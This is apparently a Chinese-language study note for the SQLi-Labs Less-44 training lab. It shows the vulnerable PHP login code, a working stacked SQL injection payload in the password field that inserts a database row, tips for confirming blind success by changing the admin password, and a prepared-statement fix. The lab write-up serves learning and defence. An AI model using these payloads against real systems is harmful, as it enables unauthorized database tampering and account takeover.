# SQLi-Labs Less-44 登录框堆叠注入（盲） 通关笔记

> L44 = L42 去掉报错输出。
>
> 页面什么都不显示，但堆叠照样在改数据。

---

## 一、这题在干什么

| 项目 | 内容 |
| --- | --- |
| 靶场 | SQLi-Labs |
| 关卡 | Less-44 (POST - Stacked Query - Blind) |
| 地址 | `http://localhost/sqli-labs/Less-44/` |
| 注入点 | `login_password` |
| 闭合 | `'` |
| 报错输出 | ❌ **没有** |

---

## 二、后台代码

```php
$username = mysqli_real_escape_string($con1, $_POST["login_user"]);
$password = $_POST["login_password"];

$sql = "SELECT * FROM users WHERE username='$username' and password='$password'";

if (@mysqli_multi_query($con1, $sql)) {
    // 什么都不打印
}
```

**连 `mysqli_error` 都没有。**

---

## 三、我的解题步骤

### 步骤 1：判断闭合（没有报错怎么办）

**只能靠"登录成功/失败"的页面差异，或者猜。**

**L44 的 SQL 和 L42 一样 → 闭合是 `'`。**

### 步骤 2：堆叠插入

```
login_user=admin
login_password=1'; insert into users(id,username,password) values(95,0x733434,0x733434) -- 
```

> `0x733434` = `s44`

**页面：空白或登录失败。**

**数据库确认：**

```
id=95, username=s44
```

**实测成功。**

### 步骤 3：清理

```sql
delete from security.users where id=95;
```

---

## 四、原理分析

### 4.1 "盲"堆叠怎么确认成功

| 方法 | 说明 |
| --- | --- |
| 查数据库 | 最直接 |
| 旁路查询 | 用 Less-1 查你插入的 id |
| **改密码后登录** | 改 admin 密码 → 用新密码登录成功 = 证明生效 |

**第三种是最"有说服力"的验证——因为它不依赖数据库客户端。**

### 4.2 和 L42 的关系

| | L42 | **L44** |
| --- | --- | --- |
| 闭合 | `'` | `'` |
| 报错 | ✅ | ❌ |
| 堆叠 | ✅ | ✅ |

**只差"报错输出"。**

---

## 五、踩坑

### 坑 1：等报错

**这关没有报错。**

**要主动设计验证方法。**

### 坑 2：以为空白 = 失败

**堆叠成功也是空白。**

### 坑 3：在用户名注入

**被转义。**

---

## 六、防御

```php
$stmt = $mysqli->prepare("SELECT * FROM users WHERE username=? AND password=?");
$stmt->bind_param('ss', $username, $password);
$stmt->execute();
```

---

## 七、总结

| 要点 | 内容 |
| --- | --- |
| 闭合 | `'` |
| 报错 | 无 |
| 堆叠 | `'; insert ... -- ` |
| 验证 | 查库 / 改密码后登录 |

**一句话**：

> **没有报错不代表没注入——只是你看不见而已。**

---

## 参考

- [sqli-labs GitHub](https://github.com/Audi-1/sqli-labs)
